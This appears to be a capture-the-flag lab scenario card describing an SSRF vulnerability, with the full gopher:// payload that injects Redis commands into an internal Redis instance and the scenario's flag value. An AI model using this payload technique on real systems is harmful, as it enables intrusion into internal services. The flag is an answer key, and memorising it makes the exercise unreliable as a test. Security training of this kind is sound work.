# Scenario 077 — SSRF via gopher:// to internal Redis

**Port:** 8077 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** SSRF-GOPHER

Send `?url=gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$3%0d%0apwn%0d%0a$3%0d%0ayes%0d%0a` then GET /check.

## Flag
`FLAG{0112a93f945c032cc58142e168e8e2d5}`
